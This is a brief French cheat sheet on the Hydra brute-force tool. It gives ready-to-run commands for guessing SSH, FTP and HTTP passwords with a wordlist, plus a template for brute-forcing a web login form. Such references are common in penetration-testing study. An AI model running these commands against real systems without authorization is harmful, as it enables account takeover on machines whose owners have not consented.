Hydra est un outil open-source puissant et rapide utilisé pour effectuer des attaques de brute force sur des services d’authentification à distance (SSH, FTP, HTTP, ...).

### SSH
Avec la commande suivante, Hydra tentera de se connecter via SSH à l'adresse `192.168.1.100` en tant que `username`, en utilisant la wordlist `wordlist.txt`.
```
hydra -l username -P wordlist.txt ssh://192.168.1.100
```

### FTP
_Simplement remplacer `ssh` par `ftp`_

### HTTP
_Remplacer `ssh` par `http-get`_

Si le site est bloqué, on pourra aussi tester la commandes suivante:
```
hydra -l username -P wordlist.txt <IP_cible> http-post-form "<localisation_page_connexion>:log=^USER^&pwd=^PASS^&<toute_information_sur_site>:F=<message_erreur>"
``` 
Cette dernière command tente de bruteforce un accès depuis une page de connexion. Pour obtenir les informations sur la page, utiliser l'inspecteur du navigateur web (puis Network, et regarder dans les détails de la request).


[Hydra notes](https://github.com/gnebbia/hydra_notes)